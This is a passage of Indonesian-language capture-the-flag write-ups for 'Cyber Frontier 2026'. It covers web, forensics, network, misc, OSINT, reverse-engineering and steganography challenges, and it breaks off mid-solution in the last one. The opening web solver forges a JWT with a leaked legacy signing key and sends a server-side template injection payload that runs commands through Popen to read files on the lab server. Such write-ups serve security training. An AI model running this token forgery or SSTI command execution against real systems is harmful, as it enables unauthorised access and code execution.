    return urllib.request.urlopen(req, timeout=10).read().decode("utf-8", errors="replace")


def post(path, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE + path, data=body, method="POST")
    return urllib.request.urlopen(req, timeout=10).read().decode("utf-8", errors="replace")


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


# 1. Kebocoran sourcemap: /static/app.js.map menyimpan sourcesContent config/legacy.js
#    yang mengungkap kunci JWT lama (kid: johar-legacy-01) yang masih diterima verifikator.
srcmap = json.loads(get("/static/app.js.map"))
legacy_src = srcmap["sourcesContent"][1]
secret = re.search(r"secret:\s*(\S+)", legacy_src).group(1)
kid = re.search(r"kid:\s*(\S+)", legacy_src).group(1)
print("legacy kid:", kid, "secret:", secret)

# 2. Login sah sebagai pembeli (kredensial demo tertulis di halaman /login) -> dapat JWT asli.
login_html = post("/login", {"username": "pembeli01", "password": "johar-demo"})
asli_token = re.search(r"<pre>(.*?)</pre>", login_html).group(1)
h_b64, p_b64, _ = asli_token.split(".")
payload_asli = json.loads(base64.urlsafe_b64decode(p_b64 + "=="))
print("token asli (buyer):", payload_asli)

# 3. Kebingungan kunci JWT: tempa token baru dengan role merchant, tetapi ditandatangani
#    dengan kunci LEGACY yang bocor, bukan kunci johar-current-01 yang tidak diketahui.
header = {"alg": "HS256", "kid": kid, "typ": "JWT"}
payload = {"sub": payload_asli["sub"], "role": "merchant"}
h = b64url(json.dumps(header, separators=(",", ":")).encode())
p = b64url(json.dumps(payload, separators=(",", ":")).encode())
sig = b64url(hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest())
forged = f"{h}.{p}.{sig}"

auth = {"Authorization": f"Bearer {forged}"}
dasbor = get("/merchant", headers=auth)
print("--- dasbor merchant (akses tak sah) ---")
print(dasbor)

laporan_path = re.search(r"tersimpan di:\s*(\S+)", dasbor).group(1)

# 4. SSTI pada /merchant/preview?template=: mesin mengevaluasi ekspresi Python murni
#    (bukan Jinja2 penuh -- tanpa {% %}, tanpa nama implisit, tetapi akses dunder penuh).
#    Urutan __subclasses__() tidak stabil antar permintaan (tampaknya proses worker
#    berbeda), jadi saring berdasarkan nama di satu ekspresi, bukan indeks posisi.
payload_ssti = (
    "{{ [c for c in ''.__class__.__mro__[1].__subclasses__() "
    f"if c.__name__=='Popen'][0](['cat','{laporan_path}'],stdout=-1).communicate() }}}}"
)
q = urllib.parse.urlencode({"template": payload_ssti})
hasil = get(f"/merchant/preview?{q}", headers=auth)
print("hasil SSTI:", hasil)

flag = re.search(r"CF2\{[^}]*\}", hasil).group(0)
print("flag:", flag)
```

![Langkah 4 - Output Eksekusi Solver Pasar Johar](screenshots/johar_step4_terminal_solver.png)

Output eksekusi:

```text
legacy kid: johar-legacy-01  secret: b7fb9c7257c3940afd60a8e28eaa9f2906a357571571443803977257b7acb2dd
token asli (buyer): {'sub': 'pembeli01', 'role': 'buyer'}
hasil SSTI: (b'CF2{web_pasar_johar_4013c0f749b871c9635a}\n', b'')
flag: CF2{web_pasar_johar_4013c0f749b871c9635a}
```

---

## Flag

```text
CF2{web_pasar_johar_4013c0f749b871c9635a}
```

---

---
title: "Sam Poo Kong"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: forensics
difficulty: medium
points: 250
flag_format: "CF2{for_sam_poo_kong_...} (objek yang dipulihkan adalah flag itu sendiri)"
author: "Tim CF26-FDD02A8E7756"
---

# Sam Poo Kong

## Ringkasan

Lima posisi fragmen objek tercampur dengan fragmen dari dua transfer lain pada kanal yang sama. Semua fragmen lolos checksum transport (CRC32), sehingga checksum bukan sinyal pembeda -- identitas objek yang benar ditentukan oleh digest SHA-256 katalog.

## Solusi

### Langkah 1: Kelompokkan fragmen per posisi

Setiap posisi (0-4) punya 3 kandidat dari 3 ID transfer berbeda (3^5 = 243 kombinasi total).

### Langkah 2: Brute-force dicocokkan dengan compressed_sha256 katalog

Karena CRC32 transport semua valid (bukan sinyal pembeda per instruksi soal), satu-satunya cara menentukan kombinasi yang benar adalah mencocokkan SHA-256 dari fragmen tergabung dengan `compressed_sha256` pada `catalogue.json`. Tepat satu dari 243 kombinasi cocok; hasilnya didekompresi zlib langsung menjadi flag.

Jalankan dari folder `writeup/` (lampiran ada di `attachments/`):

```bash
python3 -I solve-sam-poo-kong.py
```

Skrip lengkap:

```python
"""Solver untuk Sam Poo Kong (Digital Forensics, CF2026). Hanya pustaka standar."""
import csv
import hashlib
import io
import json
import sys
import tarfile
import zlib
from collections import defaultdict
from itertools import product

TAR = sys.argv[1] if len(sys.argv) > 1 else "attachments/sam-poo-kong-barang-bukti.tar"

with tarfile.open(TAR) as t:
    catalogue = json.loads(t.extractfile("catalogue.json").read())
    rows = list(csv.DictReader(io.TextIOWrapper(t.extractfile("fragments.csv"), encoding="utf-8")))

# Tiga transfer memakai kanal sama; setiap fragmen lolos checksum transport
# meski sebagian berasal dari objek lain. CRC32 bukan sinyal pembeda -- yang
# menentukan identitas objek adalah compressed_sha256 pada katalog.
by_pos = defaultdict(list)
for r in rows:
    by_pos[int(r["position"])].append(bytes.fromhex(r["hex"]))

target_hash = catalogue["compressed_sha256"]
n = catalogue["fragments"]

for combo in product(*[by_pos[p] for p in range(n)]):
    blob = b"".join(combo)
    if hashlib.sha256(blob).hexdigest() == target_hash:
        pesan = zlib.decompress(blob)
        print("blob cocok dengan compressed_sha256 katalog, panjang:", len(blob))
        print("objek (setelah zlib):", pesan)
        break
else:
    raise SystemExit("tidak ada kombinasi yang cocok dengan compressed_sha256")
```

Hasil:

```
blob cocok dengan compressed_sha256 katalog, panjang: 50
objek (setelah zlib): b'CF2{for_sam_poo_kong_da00378693800796e12b}'
```

## Flag

```
CF2{for_sam_poo_kong_da00378693800796e12b}
```

---

---
title: "Simpang Lima"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: network
difficulty: easy
points: 100
flag_format: "CF2{simpang_lima_<24 hex pertama SHA256(pesan)>}"
author: "Tim CF26-FDD02A8E7756"
---

# Simpang Lima

## Ringkasan

Rekaman paket jaringan (`simpang-lima.pcap`) hanya berisi 16 paket DNS TXT. Berdasarkan `dhcp-leases.csv` dan `incident.txt`, kita cukup mengecek alamat IP milik **`terminal-TW-204`** (`10.26.5.17`), menampilkan isi respons DNS TXT dengan `tshark`, mengambil satu-satunya sesi yang utuh (`run-7`, lengkap `1/5` sampai `5/5`), lalu mendekode potongan Base64-nya dan menghitung SHA-256 langsung dari terminal tanpa perlu membuat skrip khusus.

## Solusi

### Langkah 1: Baca Instruksi Insiden & Tabel DHCP

Kita cek isi berkas `incident.txt` dan `dhcp-leases.csv`:

```bash
$ cat incident.txt
Incident window: 2026-10-11T17:00:00Z through 2026-10-11T17:10:00Z.
Resolver: 10.26.0.53/UDP 53.
The relevant export was initiated by terminal-TW-204.
DNS TXT labels use pNN.run-ID.archive.lab. TXT data is INDEX/TOTAL:BASE64.
Reassemble by run-ID and index; accept only a complete sequence from the
leased terminal during the incident window. Decode the concatenated Base64.
The answer is the decoded ASCII text; hash it without a newline.

$ cat dhcp-leases.csv
client_id,ipv4,valid_from_utc,valid_until_utc
terminal-TW-204,10.26.5.17,2026-10-11T16:00:00Z,2026-10-11T18:00:00Z
test-laptop,10.26.5.99,2026-10-11T16:00:00Z,2026-10-11T18:00:00Z
```

Dari sini kita tahu:
- Host yang dicari adalah **`terminal-TW-204`** dengan IP **`10.26.5.17`** (sedangkan `10.26.5.99` milik `test-laptop` adalah pengecoh).
- Kita hanya menerima urutan `run-ID` yang bagiannya lengkap (`1/TOTAL` s/d `TOTAL/TOTAL`).

### Langkah 2: Periksa Paket DNS TXT dengan `tshark`

Karena ukuran `simpang-lima.pcap` sangat kecil (hanya 16 paket), kita langsung tampilkan paket respons DNS (`dns.txt`) menggunakan `tshark`:

```bash
$ tshark -r simpang-lima.pcap -Y "dns.txt" -T fields -e frame.time_utc -e ip.dst -e dns.qry.name -e dns.txt
2026-10-11T17:03:01.049999000Z	10.26.5.17	p01.run-7.archive.lab	1/5:U0wtMjA0fEFS
2026-10-11T17:03:02.049999000Z	10.26.5.17	p02.run-7.archive.lab	2/5:Q0hJVkUtMTd8
2026-10-11T17:03:03.049999000Z	10.26.5.17	p03.run-7.archive.lab	3/5:MjAyNi0xMC0x
2026-10-11T17:03:04.049999000Z	10.26.5.17	p04.run-7.archive.lab	4/5:MVQxNzowMzox
2026-10-11T17:03:05.049999000Z	10.26.5.17	p05.run-7.archive.lab	5/5:Mlo=
2026-10-11T17:03:16.049999000Z	10.26.5.17	p01.run-8.archive.lab	1/5:U0wtMjA0fEFS
2026-10-11T17:03:17.049999000Z	10.26.5.17	p02.run-8.archive.lab	2/5:Q0hJVkUtMTd8
2026-10-11T17:03:30.049999000Z	10.26.5.99	p01.run-9.archive.lab	1/1:QVVESVQtUEFSVA==
```

Dari 8 respons DNS TXT di atas, langsung terlihat:
1. **`run-9`** dikirim ke `10.26.5.99` (`test-laptop`), sehingga bukan milik `terminal-TW-204`.
2. **`run-8`** hanya memiliki bagian `1/5` dan `2/5` (tidak lengkap).
3. **`run-7`** dikirim ke `10.26.5.17` (`terminal-TW-204`) pada pukul `17:03 UTC` dan lengkap dari **`1/5` sampai `5/5`**.

### Langkah 3: Gabungkan Base64 & Hitung Hash SHA-256

Kita ambil potongan Base64 dari `run-7`, gabungkan, dekode ke teks ASCII, lalu hitung SHA-256-nya langsung di terminal:

```bash
$ tshark -r simpang-lima.pcap -Y 'ip.dst == 10.26.5.17 && dns.qry.name contains "run-7" && dns.txt' -T fields -e dns.txt | cut -d: -f2 | tr -d '\n' | base64 -d
SL-204|ARCHIVE-17|2026-10-11T17:03:12Z

$ printf "SL-204|ARCHIVE-17|2026-10-11T17:03:12Z" | sha256sum | cut -c1-24
b5531cbc45bfe17eb13942cb
```

## Flag

```text
CF2{simpang_lima_b5531cbc45bfe17eb13942cb}
```

---

---
title: "Soto Semarang"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: misc
difficulty: medium
points: 125
flag_format: "CF2{misc_soto_semarang_...}"
author: "Tim CF26-FDD02A8E7756"
---

# Soto Semarang

## Ringkasan

Pemeriksaan byte mentah (`xxd`) pada `receipts.csv` mengungkap dua label yang tampak identik di layar: `kuah hangat` (dengan spasi ASCII biasa `0x20`) dan `kuah​hangat` yang disisipi karakter *Zero-Width Space* Unicode **`U+200B`** (`e2 80 8b`). Jika kita memfilter struk yang berstatus **`approved`** dengan label `kuah\xe2\x80\x8bhangat` lalu mengurutkannya berdasarkan `position`, diperoleh tepat **65 byte** berurutan (`position = 1..65`). Setelah dibuka mask XOR linier $(13i + 7) \bmod 256$, diperoleh string Base85 yang setelah didekode dan didekompresi (`zlib`) menghasilkan flag.

## Solusi

### Langkah 1: Baca `migration.txt` & Periksa Perbedaan Byte Label di `receipts.csv`

Kita baca `migration.txt` lalu periksa beberapa baris awal `receipts.csv` menggunakan `xxd` untuk melihat perbedaan karakter pada kolom `label`:

```bash
$ cat migration.txt
Catatan migrasi data struk.
File receipts.csv berisi struk hasil migrasi dari kasir lama.
Kolom: receipt (ID struk), position (urutan), label (nama item), value (nilai), state (approved = struk sah, void = struk batal).
Struk void tidak diekspor ke pembukuan. Posisi 1-based.

$ head -n 4 receipts.csv | xxd
00000000: 7265 6365 6970 742c 706f 7369 7469 6f6e  receipt,position
00000010: 2c6c 6162 656c 2c76 616c 7565 2c73 7461  ,label,value,sta
00000020: 7465 0d0a 4438 3139 2c36 322c 6b75 6168  te..D819,62,kuah
00000030: 2068 616e 6761 742c 3634 2c61 7070 726f   hangat,64,appro
00000040: 7665 640d 0a48 3638 392c 3436 2c6b 7561  ved..H689,46,kua
00000050: 68e2 808b 6861 6e67 6174 2c32 322c 6170  h...hangat,22,ap
00000060: 7072 6f76 6564 0d0a 4538 3431 2c31 342c  proved..E841,14,
00000070: 6b75 6168 e280 8b68 616e 6761 742c 3132  kuah...hangat,12
00000080: 312c 766f 6964 0d0a                      1,void..
```

Terlihat jelas perbedaannya:
- Pada struk `D819`, kata `kuah` dan `hangat` dipisahkan spasi ASCII `0x20`.
- Pada struk `H689`, kata `kuah` dan `hangat` dipisahkan 3 byte UTF-8 **`e2 80 8b`** (*Zero-Width Space* `U+200B`).

### Langkah 2: Filter Struk `approved` pada Kanal `U+200B` & Urutkan Posisi

Sesuai `migration.txt`, struk `void` tidak diekspor. Kita filter baris yang memiliki label `kuah\xe2\x80\x8bhangat` dan status `approved`, lalu urutkan berdasarkan kolom `position` (kolom ke-2):

```bash
$ grep $'kuah\xe2\x80\x8bhangat.*,approved' receipts.csv | sort -t, -k2,2n | head -n 5
Y305,1,kuah​hangat,100,approved
D364,2,kuah​hangat,48,approved
Q860,3,kuah​hangat,90,approved
Y062,4,kuah​hangat,3,approved
W309,5,kuah​hangat,69,approved

$ grep $'kuah\xe2\x80\x8bhangat.*,approved' receipts.csv | wc -l
65
```

Terdapat tepat **65 baris** berurutan untuk `position = 1` sampai `65` dengan deretan nilai `value`:
```text
100,48,90,3,69,15,37,4,75,30,204,221,249,249,200,236,154,204,160,204,77,80,125,23,23,9,18,87,49,246,230,168,192,137,152,184,187,209,181,33,64,78,20,23,7,22,59,7,59,196,217,166,205,141,237,130,175,166,158,123,74,78,83,15,35
```

### Langkah 3: Buka Mask XOR, Base85, dan Dekompresi `zlib`

Panjang 65 byte ($13 \times 5$ karakter) merupakan panjang blok standar encoding **Base85** (52 byte biner). Stream `zlib` (`0x78 0x9c`) ketika di-encode dengan Base85 selalu diawali oleh dua karakter **`c$`** (`0x63` = 99, `0x24` = 36).
- Pada indeks $i = 0$ (`position = 1`, `value = 100`): $100 \oplus 99 = 7$
- Pada indeks $i = 1$ (`position = 2`, `value = 48`): $48 \oplus 36 = 20 = 13(1) + 7$

Ini menunjukkan tiap byte di-XOR dengan mask linier $(13i + 7) \bmod 256$. Kita lepas mask XOR tersebut lalu dekode Base85 dan `zlib`:

```bash
$ grep $'kuah\xe2\x80\x8bhangat.*,approved' receipts.csv | sort -t, -k2,2n | cut -d, -f4 | python3 -c "
import sys, base64, zlib
vals = [int(x) for x in sys.stdin]
b85 = bytes(v ^ ((13 * i + 7) & 0xff) for i, v in enumerate(vals))
print('Base85:', b85.decode())
print('Flag:  ', zlib.decompress(base64.b85decode(b85)).decode())
"
Base85: c${-~Gpf$bEKZIu&M(Q2FHX%(EK1Bvk2g=Yv`9@#OR=!DFfmL@H8f5(PpJg}Yn~5d
Flag:   CF2{misc_soto_semarang_7c98ebfd89841be13c7d}
```

## Flag

```text
CF2{misc_soto_semarang_7c98ebfd89841be13c7d}
```

---

---
title: "Stasiun Tawang"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: network
difficulty: medium
points: 300
flag_format: "CF2{net_stasiun_tawang_...}"
author: "Tim CF26-FDD02A8E7756"
---

# Stasiun Tawang

## Ringkasan

Terminal **`TW-17`** mengirim arsip terkompresi melalui query DNS berformat `session.seq.chunk.crc32.sync.archive.invalid` pada **12 Oktober 2026 pukul 09.20 WIB**. Dengan mencocokkan tabel DHCP (`dhcp.csv`), diketahui bahwa pada tanggal 12 Oktober `TW-17` menggunakan alamat IP **`192.0.2.77`**. Dari hasil ekstraksi `tshark`, setiap nomor urut (`000`–`004`) memiliki paket retransmisi duplikat serta paket pengecoh yang string `chunk`-nya sengaja dibalik. Dengan memfilter query unik dan memvalidasi nilai `CRC32` dari tiap `chunk` ASCII, kelima potongan Base32 yang sah dapat digabungkan, didekode dari Base32, dan didekompresi menggunakan `zlib` untuk memperoleh flag.

## Solusi

### Langkah 1: Identifikasi IP Terminal `TW-17` Saat Insiden

Kita periksa isi berkas `incident.txt` dan `dhcp.csv`:

```bash
$ cat incident.txt
Insiden 12 Oktober 2026 09.20 WIB. Ring buffer PCAP memakai waktu sintetis, gunakan identitas sumber dari DHCP pada waktu insiden. Capture RAW/IPv4/UDP. Format sinkronisasi: session.seq.chunk.crc32.sync.archive.invalid; CRC32 dihitung pada teks chunk ASCII. Encoding objek mengikuti format arsip zlib standar setelah base32.

$ cat dhcp.csv
asset,ip,start_utc,end_utc
TW-17,192.0.2.61,2026-10-11T00:00Z,2026-10-12T00:00Z
TW-17,192.0.2.77,2026-10-12T00:00Z,2026-10-13T00:00Z
TW-23,192.0.2.88,2026-10-12T00:00Z,2026-10-13T00:00Z
```

Waktu insiden adalah **12 Oktober 2026 pukul 09.20 WIB** (`2026-10-12T02:20Z` dalam UTC):
- Pada tanggal 11 Oktober, `TW-17` memakai IP `192.0.2.61` (sudah kedaluwarsa saat insiden).
- Pada tanggal **12 Oktober** (`2026-10-12T00:00Z` s/d `2026-10-13T00:00Z`), **`TW-17`** memegang alamat IP **`192.0.2.77`**.
- Alamat IP `192.0.2.88` adalah milik terminal lain (`TW-23`).

Maka kita cukup memfilter lalu lintas DNS yang berasal dari `ip.src == 192.0.2.77`.

### Langkah 2: Ekstraksi Query DNS Unik dengan `tshark`

Kita ekstrak nama domain (`dns.qry.name`) dari paket query DNS (`dns.flags.response == 0`) yang dikirim oleh `192.0.2.77` menuju domain `sync.archive.invalid`, lalu gunakan `sort -u` untuk membuang paket retransmisi yang duplikat:

```bash
$ tshark -r tawang.pcap -Y 'ip.src == 192.0.2.77 && dns.flags.response == 0 && dns.qry.name contains "sync.archive.invalid"' -T fields -e dns.qry.name | sort -u
b7e4.000.4FJMLWEHLVTR5GHOCP.01810e1a.sync.archive.invalid
b7e4.000.PCOHG5RTVLHEWLMJF4.01810e1a.sync.archive.invalid
b7e4.001.4HRFJ2LWYGTFOGLSEX.67deebb8.sync.archive.invalid
b7e4.001.XESLGOFTGYWL2JFRH4.67deebb8.sync.archive.invalid
b7e4.002.NREYOWWRMGDH5GP4SY.67886973.sync.archive.invalid
b7e4.002.YS4PG5HDGMRWWOYERN.67886973.sync.archive.invalid
b7e4.003.KMJW3DAS2NWFEDGMNV.220ecab4.sync.archive.invalid
b7e4.003.VNMGDEFWN2SAD3WJMK.220ecab4.sync.archive.invalid
b7e4.004.QQ4BPF2AQCAV.399b9605.sync.archive.invalid
b7e4.004.VACQA2FPB4QQ.399b9605.sync.archive.invalid
```

Terlihat pola yang sangat jelas: untuk setiap nomor urut (`000` sampai `004`), terdapat 2 variasi query dengan nilai `crc32` yang sama, di mana salah satu string merupakan kebalikan (*reversed string*) dari string lainnya (misalnya `4FJMLWEHLVTR5GHOCP` adalah kebalikan dari `PCOHG5RTVLHEWLMJF4`).

### Langkah 3: Validasi CRC32, Dekode Base32, & Dekompresi Zlib

Kita cek kandidat mana pada tiap urutan `000`–`004` yang nilai `crc32`-nya benar-benar cocok dengan teks `chunk` ASCII-nya menggunakan utilitas `crc32` di terminal:

```bash
$ for q in $(tshark -r tawang.pcap -Y 'ip.src == 192.0.2.77 && dns.flags.response == 0 && dns.qry.name contains "sync.archive.invalid"' -T fields -e dns.qry.name | sort -u); do
  seq=$(echo "$q" | cut -d. -f2)
  chunk=$(echo "$q" | cut -d. -f3)
  crc=$(echo "$q" | cut -d. -f4)
  calc=$(crc32 <(printf "%s" "$chunk"))
  [ "$crc" = "$calc" ] && echo "$seq: $chunk (crc32=$calc VALID)"
done
000: PCOHG5RTVLHEWLMJF4 (crc32=01810e1a VALID)
001: XESLGOFTGYWL2JFRH4 (crc32=67deebb8 VALID)
002: YS4PG5HDGMRWWOYERN (crc32=67886973 VALID)
003: KMJW3DAS2NWFEDGMNV (crc32=220ecab4 VALID)
004: VACQA2FPB4QQ (crc32=399b9605 VALID)
```

Setelah kelima potongan yang valid (`000` s/d `004`) digabungkan dan diberi padding `====` agar panjang Base32 menjadi kelipatan 8 karakter (`84 + 4 = 88`), kita dekode dengan `base32 -d` dan dekompresi stream `zlib`-nya:

```bash
$ printf "PCOHG5RTVLHEWLMJF4XESLGOFTGYWL2JFRH4YS4PG5HDGMRWWOYERNKMJW3DAS2NWFEDGMNVVACQA2FPB4QQ====" | base32 -d | python3 -c "import sys,zlib; print(zlib.decompress(sys.stdin.buffer.read()).decode())"
CF2{net_stasiun_tawang_3f23688e9ec86ed8f458}
```

## Flag

```text
CF2{net_stasiun_tawang_3f23688e9ec86ed8f458}
```

---

---
title: "Tahu Gimbal"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: osint
difficulty: easy
points: 50
flag_format: "CF2{osint_tahu_gimbal_<24 karakter pertama SHA256(teks tersebut)>}"
author: "Tim CF26-FDD02A8E7756"
---

# Tahu Gimbal

## Ringkasan

Berdasarkan `ulasan.txt`, target yang dicari adalah lapak milik **Mas Bambang** dengan **gerobak hijau** di **sektor timur** yang berstatus **aktif**. Dari `direktori.csv`, satu-satunya baris yang memenuhi seluruh kriteria tersebut adalah **`LP-118`** (`Bambang Tri Laksono,hijau,timur,0427,aktif`) dengan nomor tempat **`0427`**. String `LP-118|0427` menghasilkan 24 karakter pertama SHA-256 `ae8ce48b3354a033921df804`.

## Solusi

### Langkah 1: Baca `ulasan.txt` dan Filter `direktori.csv`

Kita periksa isi `ulasan.txt` dan seluruh isi `direktori.csv`:

```bash
$ cat ulasan.txt
Ulasan 12 Oktober 2026: Mas Bambang, gerobak hijau, sektor timur. Direktori terlampir berlaku pada tanggal ulasan.

$ grep "Bambang.*hijau,timur,.*,aktif" direktori.csv
LP-118,Bambang Tri Laksono,hijau,timur,0427,aktif
```

Dari hasil pencarian tersebut diperoleh:
- `ID_LAPAK`: **`LP-118`**
- `NOMOR_TEMPAT`: **`0427`**

Maka jawaban kanonis dengan format `ID_LAPAK|NOMOR_TEMPAT` adalah:
```text
LP-118|0427
```

### Langkah 2: Hitung Hash SHA-256 Flag

Kita hitung SHA-256 dari string `LP-118|0427` tanpa newline:

```bash
$ printf "LP-118|0427" | sha256sum
ae8ce48b3354a033921df804a46ddbbbd2e235ab5e553650f03e3823d803fd55  -
```

## Flag

```text
CF2{osint_tahu_gimbal_ae8ce48b3354a033921df804}
```

---

---
title: "Tanjung Mas"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: reverse
difficulty: medium
points: 300
flag_format: "CF2{rev_tanjung_mas_...}"
author: "Tim CF26-FDD02A8E7756"
---

# Tanjung Mas

## Ringkasan

Binary ELF 64-bit `manifest` menerima argumen `SERIAL8` sepanjang 8 byte, membaginya menjadi dua nilai `uint32` little-endian $(L_0, R_0)$, lalu mengenkripsinya melalui **16 putaran jaringan Feistel** menggunakan 16 kunci putaran di `.rodata` (`0x2080`). Hasil akhirnya dibandingkan terhadap $(L_{16}, R_{16}) = (\text{0xbdae4507}, \text{0x781b2a2c})$. Dengan membalikkan ke-16 putaran Feistel tersebut dari belakang ke depan, diperoleh serial **`SKcnbmGE`**, yang ketika dijalankan melalui `./manifest SKcnbmGE` langsung mencetak flag.

## Solusi

### Langkah 1: Baca Instruksi & Disassembly Binary `manifest`

Kita periksa isi `README.txt`, lalu bongkar instruksi assembly pada section `.text` dan konstanta pada `.rodata` menggunakan `objdump`:

```bash
$ cat README.txt
ELF x86-64 Linux, glibc. Jalankan ./manifest SERIAL8. Bila atribut executable hilang saat ekstraksi ZIP, gunakan chmod +x manifest. Analisis statis cukup dan diperbolehkan; tidak memerlukan jaringan atau hak admin.

$ objdump -d -M intel -j .text manifest
...
    11a9: e8 d2 fe ff ff        call   1080 <strlen@plt>
    11ae: 48 83 f8 08           cmp    rax,0x8
    11b2: 74 20                 je     11d4
...
    1205: 48 8d 0d 74 0e 00 00  lea    rcx,[rip+0xe74]        # 0x2080 (16 round keys)
    120c: 4c 8d 41 40           lea    r8,[rcx+0x40]          # 0x20c0 (end of keys)
    1210: 89 d0                 mov    eax,edx                # eax = R
    1212: 33 01                 xor    eax,DWORD PTR [rcx]    # eax = R ^ K[i]
    1214: c1 c0 05              rol    eax,0x5                # eax = ROL32(R ^ K[i], 5)
    1217: 89 d7                 mov    edi,edx                # edi = R
    1219: c1 c7 0d              rol    edi,0xd                # edi = ROL32(R, 13)
    121c: 01 f8                 add    eax,edi                # eax = f(R, K[i])
    121e: 89 d7                 mov    edi,edx                # new_L = R
    1220: 31 f0                 xor    eax,esi                # new_R = L ^ f(R, K[i])
    1222: 89 c2                 mov    edx,eax
    1224: 48 83 c1 04           add    rcx,0x4
    1228: 89 fe                 mov    esi,edi
    122a: 49 39 c8              cmp    r8,rcx
    122d: 75 e1                 jne    1210
    122f: 81 ff 07 45 ae bd     cmp    edi,0xbdae4507         # cek L_16 == 0xbdae4507
    1235: 0f 85 c6 00 00 00     jne    1301
    123b: 3d 2c 2a 1b 78        cmp    eax,0x781b2a2c         # cek R_16 == 0x781b2a2c
```

Kita lihat juga isi `.rodata` pada offset `0x2080`:

```bash
$ objdump -s -j .rodata manifest
Contents of section .rodata:
 2000 01000200 75736167 653a206d 616e6966  ....usage: manif
 2010 65737420 53455249 414c3800 73657269  est SERIAL8.seri
 2020 616c2072 656a6563 74656400 00000000  al rejected.....
 2030 00000000 00000000 00000000 00000000  ................
 2040 66b37835 60883a44 980b6022 ea312dbb  f.x5`.:D..`".1-.
 2050 13a07619 b0839328 9a701e15 50b22de4  ..v....(.p..P.-.
 2060 5125d1ef 11b5242a 56000000 00000000  Q%....$*V.......
 2070 00000000 00000000 00000000 00000000  ................
 2080 f78840ba a2dbdfb3 9dd27541 82457716  ..@.......uA.Ew.
 2090 d5c509ea 525b2058 0895b682 5332bf9b  ....R[ X....S2..
 20a0 98f24951 05b6aa0e c43e4383 b828094c  ..IQ.....>C..(.L
 20b0 a4a975b0 ff9bb613 86d6260e 8f3ab8a9  ..u.......&..:..
```

### Langkah 2: Balikkan 16 Putaran Feistel

Pada setiap putaran $i \in \{0, \dots, 15\}$, fungsi Feistel yang dijalankan pada alamat `0x1210`–`0x122d` adalah:
$$f(R, K_i) = \left(\text{ROL}_{32}(R \oplus K_i,\; 5) + \text{ROL}_{32}(R,\; 13)\right) \bmod 2^{32}$$
$$L_{i+1} = R_i, \quad R_{i+1} = L_i \oplus f(R_i, K_i)$$

Untuk membalikkan tiap putaran dari $(L_{16}, R_{16}) = (\text{0xbdae4507}, \text{0x781b2a2c})$ kembali ke $(L_0, R_0)$, kita cukup menghitung mundur untuk $K_{15}$ turun ke $K_0$:
$$R_i = L_{i+1}, \quad L_i = R_{i+1} \oplus f(L_{i+1}, K_i)$$

Kita jalankan perhitungan invers Feistel tersebut di terminal:

```bash
$ python3 -c "
import struct
rol = lambda v, c: ((v << c) | (v >> (32 - c))) & 0xffffffff
f   = lambda r, k: (rol(r ^ k, 5) + rol(r, 13)) & 0xffffffff
keys = struct.unpack_from('<16I', open('manifest','rb').read(), 0x2080)
L, R = 0xbdae4507, 0x781b2a2c
for k in reversed(keys):
    L, R = R ^ f(L, k), L
print(struct.pack('<II', L, R).decode())
"
SKcnbmGE
```

### Langkah 3: Jalankan `./manifest` dengan Serial yang Dipulihkan

Setelah mendapatkan serial **`SKcnbmGE`**, kita jalankan langsung binary `./manifest` dengan argumen tersebut:

```bash
$ ./manifest SKcnbmGE
CF2{rev_tanjung_mas_7d666448bc5641697c86}
```

## Flag

```text
CF2{rev_tanjung_mas_7d666448bc5641697c86}
```

---

---
title: "Tugu Muda"
ctf: "Cyber Frontier 2026 - Penyisihan Online"
date: 2026-10-31
category: forensics
difficulty: hard
points: 500
flag_format: "CF2{for_tugu_muda_...}"
author: "Tim CF26-FDD02A8E7756"
---

# Tugu Muda

## Ringkasan

Sebuah ekspor arsip terjadi pada **12 Oktober 2026 pukul 00.04 WIB**. Tantangan ini meminta kita mengorelasikan log kejadian kamera (`camera-events.csv` dalam zona waktu UTC) dengan jadwal rotasi sandi radio (`radio-shifts.csv` dalam zona waktu WIB/UTC+7) untuk menemukan citra pembawa pesan, nilai `nonce`, dan `phrase` yang aktif. Selanjutnya, muatan diekstrak dari LSB kanal Biru (B) pada koordinat piksel yang diacak secara deterministik dan didekripsi mengikuti spesifikasi frame `TM3` pada `format-ekspor.txt`.

## Solusi

### Langkah 1: Korelasi Waktu Insiden (WIB vs UTC)

Waktu ekspor arsip pada soal adalah **12 Oktober 2026 pukul 00.04 WIB** (`2026-10-12T00:04:00+07:00`).

1. **Log Kamera (`camera-events.csv`):**
   Karena kolom waktu pada `camera-events.csv` menggunakan UTC (`WIB - 7 jam`), maka `2026-10-12 00:04:00 WIB` setara dengan **`2026-10-11T17:04:00Z`**. Baris yang cocok pada `camera-events.csv` adalah:
   ```text
   export,2026-10-11T17:04:00Z,kamera-42.png,TM-7419
   ```
   Dari sini diperoleh berkas target **`kamera-42.png`** dan nilai nonce **`TM-7419`**.

2. **Jadwal Sandi Radio (`radio-shifts.csv`):**
   Waktu `2026-10-12T00:04:00+07:00` berada di dalam interval `[2026-10-12T00:00:00+07:00, 2026-10-12T00:15:00+07:00)`. Baris yang cocok pada `radio-shifts.csv` adalah:
   ```text
   2026-10-12T00:00:00+07:00,2026-10-12T00:15:00+07:00,lentera-menjaga-arah
   ```
   Dari sini diperoleh sandi radio aktif (`phrase`): **`lentera-menjaga-arah`**.

### Langkah 2: Ekstraksi PRNG LSB & Dekripsi Frame TM3

Mengikuti spesifikasi pada `format-ekspor.txt`:
- Turunkan kunci enkripsi dan autentikasi: `key = SHA256(UTF8("lentera-menjaga-arah|TM-7419"))`.
- Kumpulkan kandidat koordinat piksel `(x, y)` secara raster (`y` dari atas ke bawah, `x` dari kiri ke kanan) yang memenuhi `(x + 2*y) % 5 == 0`.
- Acak urutan kandidat memakai `random.Random(int.from_bytes(SHA256(UTF8("TM-7419")).digest(), "big")).shuffle(candidates)`.
- Baca bit paling rendah (LSB) kanal Biru (`B & 1`) sesuai urutan list hasil pengacakan, lalu susun per 8 bit menjadi byte secara MSB-first.
